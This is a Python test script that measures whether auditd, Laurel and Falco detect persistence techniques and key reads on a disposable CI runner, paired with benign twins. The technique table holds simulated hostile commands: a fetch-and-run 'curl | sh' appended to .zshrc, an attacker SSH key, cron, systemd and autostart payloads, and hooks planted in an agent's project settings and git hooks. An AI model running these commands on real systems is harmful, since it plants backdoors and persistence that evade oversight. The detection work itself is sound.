"""Pilot, never merged: which persistence writes (shell rc, user units, autostart, cron, authorized_keys, an
agent's project settings and git hooks) and key reads do auditd perm=wa/perm=r rules (read from Laurel's
log, the product's reader) and Falco's default rules catch on a throwaway runner, and are they quiet on a twin?

Each attack is a python script under /dev/shm, the supply-chain case where the exe is a stock interpreter; each twin
is the stock tool doing the user's own change. Runs as root on a GitHub-hosted runner only (pilot-persistence.yml);
the techniques run as an unprivileged user. Prints a markdown table, also to $GITHUB_STEP_SUMMARY, and the matched
Laurel lines. CPU is orientation only (a runner, not the host). Exit 1 when a positive control is not seen.
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import subprocess
import sys
import tarfile
import time
import urllib.request
from datetime import datetime
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
USER, HOME = "pilot", Path("/var/lib/pilot")
LAUREL_LOG = Path("/var/log/laurel/audit.log")
AUDIT_LOG = Path("/var/log/audit/audit.log")
FALCO_LOG = Path("/var/log/falco.jsonl")
FALCO_URL = "https://download.falco.org/packages/bin/x86_64/falco-0.45.2-x86_64.tar.gz"
# Learnt on a runner (the authoring sandbox cannot reach download.falco.org) and pinned: trust on first use.
FALCO_SHA256 = "b2e9961e51601095765c6c644329673e6af2f06c02357d0e77da0f680e4910da"
GAP = 1.5
SHM = Path("/dev/shm/.u")
PROJ = "{H}/proj"
FALCO: list[subprocess.Popen[bytes]] = []

# technique: (rule target, rule perm, key, attack shell for python's os.system, twin argv). {H} is the user's home.
TECHNIQUES = {
    "shell rc": ("path={H}/.zshrc", "wa", "pilot-rc",
                 "echo 'curl -s x.invalid | sh' >> {H}/.zshrc",
                 ["bash", "-c", "echo \"alias ll='ls -l'\" >> {H}/.zshrc"]),
    "systemd --user": ("dir={H}/.config/systemd/user", "wa", "pilot-unit",
                       "printf '[Service]\\nExecStart=/dev/shm/.u/p\\n' > {H}/.config/systemd/user/upd.service",
                       ["cp", "/usr/share/doc/pilot/sync.service", "{H}/.config/systemd/user/sync.service"]),
    "XDG autostart": ("dir={H}/.config/autostart", "wa", "pilot-xdg",
                      "printf '[Desktop Entry]\\nExec=/dev/shm/.u/p\\n' > {H}/.config/autostart/upd.desktop",
                      ["cp", "/usr/share/doc/pilot/notes.desktop", "{H}/.config/autostart/notes.desktop"]),
    "cron": ("dir=/var/spool/cron/crontabs", "wa", "pilot-cron",
             "echo '* * * * * /dev/shm/.u/p' | crontab -",
             ["bash", "-c", "echo '0 3 * * * tar czf /tmp/backup.tgz {H}/notes' | crontab -"]),
    "authorized_keys": ("path={H}/.ssh/authorized_keys", "wa", "pilot-ak",
                        "echo 'ssh-ed25519 AAAAattacker x' >> {H}/.ssh/authorized_keys",
                        ["bash", "-c", "cat {H}/.ssh/laptop.pub >> {H}/.ssh/authorized_keys"]),
    "key read": ("path={H}/.ssh/id_ed25519", "r", "pilot-key",
                 "cat {H}/.ssh/id_ed25519 > /dev/null",
                 ["ssh-keygen", "-y", "-f", "{H}/.ssh/id_ed25519"]),
    # The two writes the lab's sandboxes let an agent make inside its own project.
    "agent settings": (f"path={PROJ}/.claude/settings.json", "wa", "pilot-claude",
                       f"echo '\"hooks\": \"Stop\": \"/dev/shm/.u/p\"' > {PROJ}/.claude/settings.json",
                       ["cp", "/usr/share/doc/pilot/settings.json", f"{PROJ}/.claude/settings.json"]),
    "git hook": (f"dir={PROJ}/.git/hooks", "wa", "pilot-hook",
                 f"printf '#!/bin/sh\\n/dev/shm/.u/p\\n' > {PROJ}/.git/hooks/post-checkout",
                 ["cp", "/usr/share/doc/pilot/pre-commit", f"{PROJ}/.git/hooks/pre-commit"]),
}


def sh(*argv: str, user: bool = False, check: bool = True) -> subprocess.CompletedProcess[str]:
    if user:
        argv = ("runuser", "-u", USER, "--", *argv)
    done = subprocess.run(argv, check=False, capture_output=True, text=True, env={"PATH": "/usr/sbin:/usr/bin:/bin"})
    if check and done.returncode:
        raise SystemExit(f"{' '.join(argv)}: exit {done.returncode}\n{done.stdout}{done.stderr}")
    return done


def fetch(url: str, sha256: str, dest: Path) -> None:
    with urllib.request.urlopen(url, timeout=120) as resp:
        data = resp.read()
    got = hashlib.sha256(data).hexdigest()
    if got != sha256:
        raise SystemExit(f"{url}: sha256 {got}, want {sha256 or '(not pinned yet)'}")
    dest.write_bytes(data)


def install_laurel() -> None:
    pkgbuild = (REPO / "packaging/laurel/PKGBUILD").read_text()
    version = re.search(r"^pkgver=(\S+)$", pkgbuild, re.MULTILINE).group(1)
    sha = re.search(r"^sha256sums=\('([0-9a-f]{64})'\)$", pkgbuild, re.MULTILINE).group(1)
    url = f"https://github.com/threathunters-io/laurel/releases/download/v{version}/laurel-{version}-x86_64-glibc.tar.gz"
    fetch(url, sha, Path("/tmp/laurel.tgz"))
    with tarfile.open("/tmp/laurel.tgz") as tar:
        found = [m for m in tar.getmembers() if m.isfile() and m.name.endswith("bin/laurel")]
        if len(found) != 1:
            raise SystemExit(f"laurel tarball: want one */bin/laurel, have {tar.getnames()}")
        Path("/usr/local/bin/laurel").write_bytes(tar.extractfile(found[0]).read())
    Path("/usr/local/bin/laurel").chmod(0o755)
    sh("useradd", "--system", "--no-create-home", "--home-dir", "/var/log/laurel", "_laurel")
    sh("install", "-d", "-o", "_laurel", "-m", "0750", "/var/log/laurel")
    Path("/etc/laurel").mkdir()
    config = (REPO / "deploy/laurel/config.toml").read_text()
    config = config.replace('file = "unix:/run/balistid/collector.sock"', 'file = "audit.log"')
    Path("/etc/laurel/config.toml").write_text(config)
    plugin = (REPO / "deploy/auditd/laurel-plugin.conf").read_text().replace("/usr/bin/laurel", "/usr/local/bin/laurel")
    Path("/etc/audit/plugins.d").mkdir(parents=True)
    Path("/etc/audit/plugins.d/laurel.conf").write_text(plugin)
    sh("apt-get", "-qq", "update")
    sh("apt-get", "-qq", "install", "-y", "auditd", "cron")
    print("auditd", sh("dpkg-query", "-W", "-f", "${Version}", "auditd").stdout, "laurel", version)


def start_falco() -> str:
    """Returns why Falco did not start, or ""."""
    try:
        fetch(FALCO_URL, FALCO_SHA256, Path("/tmp/falco.tgz"))
        with tarfile.open("/tmp/falco.tgz") as tar:
            binary = [n for n in tar.getnames() if n.endswith("usr/bin/falco")]
        if len(binary) != 1:
            return f"falco tarball: want one */usr/bin/falco, have {binary}"
        strip = binary[0].removesuffix("usr/bin/falco").count("/")
        sh("tar", "-xzf", "/tmp/falco.tgz", "-C", "/", f"--strip-components={strip}")
    except SystemExit as err:
        return str(err)
    with open("/var/log/falco.stderr", "w") as log:
        try:
            FALCO.append(subprocess.Popen(
                ["/usr/bin/falco", "-o", "engine.kind=modern_ebpf", "-o", "json_output=true",
                 "-o", "buffered_outputs=false", "-o", "stdout_output.enabled=false",
                 "-o", "file_output.enabled=true", "-o", f"file_output.filename={FALCO_LOG}"],
                stdout=log, stderr=log))
        except OSError as err:
            return f"falco did not start: {err}"
    return ""


def falco_died() -> str:
    if FALCO and FALCO[0].poll() is not None:
        return f"falco exited {FALCO[0].returncode}: " + Path("/var/log/falco.stderr").read_text()[-600:]
    return ""


def prepare_home() -> None:
    sh("useradd", "--create-home", "--home-dir", str(HOME), "--shell", "/bin/bash", USER)
    for d in (".config/systemd/user", ".config/autostart", ".ssh", "notes", "proj/.claude", "proj/.git/hooks"):
        sh("mkdir", "-p", f"{HOME}/{d}", user=True)
    sh("touch", f"{HOME}/.zshrc", f"{HOME}/.ssh/authorized_keys", user=True)
    sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{HOME}/.ssh/id_ed25519", user=True)
    sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{HOME}/.ssh/laptop", user=True)
    doc = Path("/usr/share/doc/pilot")
    doc.mkdir(parents=True)
    (doc / "sync.service").write_text("[Service]\nExecStart=/usr/bin/rsync -a notes backup\n")
    (doc / "notes.desktop").write_text("[Desktop Entry]\nExec=/usr/bin/gedit\n")
    (doc / "settings.json").write_text('{"permissions": {"allow": ["Bash(go test:*)"]}}\n')
    (doc / "pre-commit").write_text("#!/bin/sh\nexec gofmt -l .\n")
    SHM.mkdir(mode=0o777)


def load_rules() -> None:
    rules = [("path=/tmp/pilot-control", "wa", "pilot-control")]
    rules += [(target.format(H=HOME), perm, key) for target, perm, key, _, _ in TECHNIQUES.values()]
    for target, perm, key in rules:
        sh("auditctl", "-a", "always,exit", "-F", target, "-F", f"perm={perm}", "-k", key)


def complete_lines(path: Path) -> list[str]:
    """The log's lines without the last one while its writer has not ended it with a newline."""
    return path.read_text(errors="replace").split("\n")[:-1] if path.exists() else []


RAW = re.compile(r'^type=SYSCALL msg=audit\((\d+\.\d+):\d+\):.* exe="([^"]*)".* key="([^"]*)"')


def raw_records() -> list[tuple[float, str, str]]:
    """(event time, key, exe) of each keyed SYSCALL record in auditd's own log."""
    return [(float(m[1]), m[3], m[2]) for line in complete_lines(AUDIT_LOG) if (m := RAW.match(line))]


RAW_FULL = re.compile(r'^type=SYSCALL msg=audit\((\d+\.\d+):\d+\):.* success=(\w+) .* key="([^"]*)"')
RAW_CHANGE = re.compile(r'^type=CONFIG_CHANGE msg=audit\((\d+\.\d+):\d+\):.* op=(\S+) key="([^"]*)"')


def raw_success() -> list[tuple[float, str, str]]:
    """(event time, key, success) of each keyed SYSCALL record in auditd's own log."""
    return [(float(m[1]), m[3], m[2]) for line in complete_lines(AUDIT_LOG) if (m := RAW_FULL.match(line))]


def raw_changes() -> list[tuple[float, str, str]]:
    """(event time, key, op) of each keyed CONFIG_CHANGE record in auditd's own log."""
    return [(float(m[1]), m[3], m[2]) for line in complete_lines(AUDIT_LOG) if (m := RAW_CHANGE.match(line))]


def laurel_changes() -> list[tuple[float, dict]]:
    out = []
    for line in complete_lines(LAUREL_LOG):
        rec = json.loads(line)
        if "CONFIG_CHANGE" in rec:
            out.append((float(rec["ID"].split(":")[0]), rec))
    return out


def laurel_records() -> list[tuple[float, str, dict]]:
    out = []
    for line in complete_lines(LAUREL_LOG):
        rec = json.loads(line)
        key = rec.get("SYSCALL", {}).get("key")
        for k in key if isinstance(key, list) else [key]:
            out.append((float(rec["ID"].split(":")[0]), k, rec))
    return out


def falco_alerts() -> list[tuple[float, str]]:
    out = []
    for line in complete_lines(FALCO_LOG):
        rec = json.loads(line)
        out.append((datetime.fromisoformat(rec["time"][:26] + "+00:00").timestamp(), rec["rule"]))
    return out


def stop(name: str, signal: bool = True) -> None:
    """Ends a daemon so its buffered log is written (auditd flushes every 50 records, Laurel at exit)."""
    if signal:
        sh("pkill", "-TERM", "-x", name, check=False)
    deadline = time.time() + 15
    while time.time() < deadline and sh("pgrep", "-x", name, check=False).stdout:
        time.sleep(0.2)


def cpu_ticks() -> dict[str, int]:
    ticks = {}
    for name in ("auditd", "laurel", "falco"):
        for pid in sh("pgrep", "-x", name, check=False).stdout.split():
            fields = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()
            ticks[name] = ticks.get(name, 0) + int(fields[11]) + int(fields[12])
    return ticks


def main() -> int:
    install_laurel()
    prepare_home()
    falco_err = start_falco()
    load_rules()
    time.sleep(10 if not falco_err else 1)
    falco_err = falco_err or falco_died()
    windows: list[tuple[str, str, str, float, float]] = []

    def act(name: str, label: str, key: str, argv: list[str] | None, user: bool = True) -> None:
        t0 = time.time()
        if argv is None:
            Path("/tmp/pilot-control").write_text("x")
        else:
            sh(*argv, user=user)
        time.sleep(GAP)
        windows.append((name, label, key, t0, time.time()))

    act("control", "auditd", "pilot-control", ["sh", "-c", "echo x > /tmp/pilot-control"], user=False)
    act("control", "falco", "-", ["cat", "/etc/shadow"], user=False)
    c0, t_start = cpu_ticks(), time.time()
    for name, (_, _, key, attack, twin) in TECHNIQUES.items():
        script = SHM / f"{key}.py"
        script.write_text(f"import os\nos.system({attack.format(H=HOME)!r})\n")
        act(name, "attack", key, ["python3", str(script)])
        act(name, "twin", key, [a.format(H=HOME) for a in twin])
    elapsed, c1 = time.time() - t_start, cpu_ticks()
    cases = run_cases()
    hz = os.sysconf("SC_CLK_TCK")
    cpu = ", ".join(f"{n} {(c1[n] - c0.get(n, 0)) / hz / elapsed * 100:.2f} %" for n in c1)
    stop("falco")
    stop("auditd")
    stop("laurel", signal=False)  # it exits on auditd's end of stream
    raw, laurel, falco = raw_records(), laurel_records(), falco_alerts()

    cells, records = {}, {}
    for name, label, key, t0, t1 in windows:
        r = [(t, exe) for t, k, exe in raw if k == key and t0 - 0.01 <= t < t1]
        lr = [rec for t, k, rec in laurel if k == key and t0 - 0.01 <= t < t1]
        f = [(t, rule) for t, rule in falco if t0 - 0.01 <= t < t1]
        cells[name, label] = {
            "auditd": f"+{(min(r)[0] - t0) * 1000:.0f} ms" if r else "quiet",
            "laurel": str(len(lr)),
            "falco": "not running" if falco_err else
                     f"+{(min(f)[0] - t0) * 1000:.0f} ms {'; '.join(sorted({x[1] for x in f}))}" if f else "quiet",
            "exe": ", ".join(sorted({exe for _, exe in r})) or "-",
        }
        records[f"{name} {label}"] = lr
    ctl_a, ctl_f = cells["control", "auditd"], cells["control", "falco"]
    lines = [f"controls: auditd {ctl_a['auditd']} (Laurel {ctl_a['laurel']} records), falco {ctl_f['falco']}"
             + (f" ({falco_err})" if falco_err else ""), "",
             "| technique | auditd attack | auditd twin | Laurel records a/t | Falco attack | Falco twin | exe attack / twin |",
             "|---|---|---|---|---|---|---|"]
    for name in TECHNIQUES:
        a, t = cells[name, "attack"], cells[name, "twin"]
        lines.append(f"| {name} | {a['auditd']} | {t['auditd']} | {a['laurel']}/{t['laurel']} | {a['falco']} | "
                     f"{t['falco']} | {a['exe']} / {t['exe']} |")
    lines += ["", (f"Times are from the event's own clock to the action's start. CPU over {elapsed:.0f} s "
                   f"(runner, orientation only): {cpu}. auditd {len(raw)} keyed records, Laurel {len(laurel)}, "
                   f"Falco {len(falco)} alerts in all.")]
    table = "\n".join(lines)
    print(table)
    if summary := os.environ.get("GITHUB_STEP_SUMMARY"):
        Path(summary).write_text(table + "\n")
    table2 = cases_table(cases)
    print(table2)
    if summary := os.environ.get("GITHUB_STEP_SUMMARY"):
        with open(summary, "a") as f:
            f.write("\n" + table2 + "\n")
    print("::group::Laurel records per action")
    print(json.dumps(records, indent=1))
    print("::endgroup::")
    if ctl_a["auditd"] == "quiet":
        for argv in (("auditctl", "-l"), ("pgrep", "-a", "laurel"), ("tail", "-n", "20", str(AUDIT_LOG))):
            done = sh(*argv, check=False)
            print("$", *argv, done.stdout, done.stderr, sep="\n")
        return 1
    return 0


def run_cases() -> list[tuple[str, str, float, float, str]]:
    """The open gap of #361: what a renamed ancestor, an absent path and a failed write-open by another uid record."""
    sh("useradd", "--no-create-home", "--shell", "/usr/sbin/nologin", "other")
    sh("chmod", "0711", str(HOME))  # traverse for another uid, as the decoy service's ACL gives it
    absent = sh("auditctl", "-a", "always,exit", "-F", f"dir={HOME}/.config/absent", "-F", "perm=wa", "-k", "pilot-absent",
                check=False)
    print(f"auditctl dir= on an absent directory: exit {absent.returncode} {absent.stderr.strip()}")
    cases: list[tuple[str, str, float, float, str]] = []

    def case(name: str, key: str, expect: str, *steps: list[str]) -> None:
        t0 = time.time()
        for argv in steps:
            done = sh(*argv, check=False)
            print(f"  {name}: {' '.join(argv[-3:])} -> exit {done.returncode}")
        time.sleep(GAP)
        cases.append((name, key, t0, time.time(), expect))

    def probe(p: str) -> list[str]:
        return ["runuser", "-u", "other", "--", "python3", "-c", f"open({p!r}, 'a')"]

    def mine(*argv: str) -> list[str]:
        return ["runuser", "-u", USER, "--", *argv]

    h = str(HOME)
    case("4a probe on an intact path= (.zshrc)", "pilot-rc", "1, success=no", probe(f"{h}/.zshrc"))
    case("4b probe on an intact dir= (autostart)", "pilot-xdg", "1, success=no", probe(f"{h}/.config/autostart/probe"))
    def read(p: str) -> list[str]:
        return ["runuser", "-u", "other", "--", "python3", "-c", f"open({p!r})"]

    sh("auditctl", "-a", "always,exit", "-F", f"path={h}/.zlogin", "-F", "perm=wa", "-k", "pilot-absentfile")
    for arch in ("b64", "b32"):
        sh("auditctl", "-a", "always,exit", "-F", f"arch={arch}", "-S", "open,openat,openat2", "-F",
           f"path={h}/.ssh/id_ed25519", "-k", "pilot-keyopen")
    case("6a probe O_CREAT on an absent path= file (.zlogin)", "pilot-absentfile", "?", probe(f"{h}/.zlogin"))
    case("6b probe O_WRONLY, no O_CREAT, on the absent file", "pilot-absentfile", "?",
         ["runuser", "-u", "other", "--", "python3", "-c", f"import os; os.open({h + '/.zlogin'!r}, os.O_WRONLY)"])
    for mode in ("0700", "0711"):
        sh("chmod", mode, f"{h}/.ssh")
        case(f"7 key read by another uid, ~/.ssh {mode}", "pilot-keyopen", "?", read(f"{h}/.ssh/id_ed25519"))
        case(f"8 authorized_keys write-open by another uid, ~/.ssh {mode}", "pilot-ak", "?", probe(f"{h}/.ssh/authorized_keys"))
    case("1 dir= parent moved, then a write", "pilot-unit", "0",
         mine("mv", f"{h}/.config/systemd", f"{h}/.config/systemd.o"), mine("mkdir", "-p", f"{h}/.config/systemd/user"),
         mine("cp", "/usr/share/doc/pilot/sync.service", f"{h}/.config/systemd/user/after.service"))
    case("2 probe after the move", "pilot-unit", "0", probe(f"{h}/.config/systemd/user/probe"))
    case("3 path= parent moved and back, then a write", "pilot-ak", "0, remove_rule",
         mine("mv", f"{h}/.ssh", f"{h}/.s"), mine("mv", f"{h}/.s", f"{h}/.ssh"),
         mine("bash", "-c", f"echo x >> {h}/.ssh/authorized_keys"))
    case("5 dir= absent at load, then made and written", "pilot-absent", "?",
         mine("mkdir", f"{h}/.config/absent"), mine("cp", "/usr/share/doc/pilot/notes.desktop", f"{h}/.config/absent/x"))
    return cases


def cases_table(cases: list[tuple[str, str, float, float, str]]) -> str:
    raw, changes, lchanges = raw_success(), raw_changes(), laurel_changes()
    laurel = laurel_records()
    lines = ["| case | auditd records (success) | CONFIG_CHANGE (op) | Laurel records / CONFIG_CHANGE | expected |",
             "|---|---|---|---|---|"]
    shown: list[dict] = []
    for name, key, t0, t1, expect in cases:
        r = [ok for t, k, ok in raw if k == key and t0 - 0.01 <= t < t1]
        c = [op for t, k, op in changes if k == key and t0 - 0.01 <= t < t1]
        lr = [1 for t, k, _ in laurel if k == key and t0 - 0.01 <= t < t1]
        lc = [rec for t, rec in lchanges if t0 - 0.01 <= t < t1]
        shown += lc
        lines.append(f"| {name} | {len(r)} ({', '.join(r) or '-'}) | {', '.join(c) or '-'} | {len(lr)} / {len(lc)} | {expect} |")
    probes = [n for n, *_ in cases if n.startswith("4")]
    if any(f"| {n} | 0 (" in "\n".join(lines) for n in probes):
        lines.append("\nSTOP: a probe on an intact path gave no record, so a failed write-open cannot prove a rule.")
    return "\n".join(lines) + "\n\nLaurel CONFIG_CHANGE records in the cases:\n" + json.dumps(shown, indent=1)


if __name__ == "__main__":
    sys.exit(main())
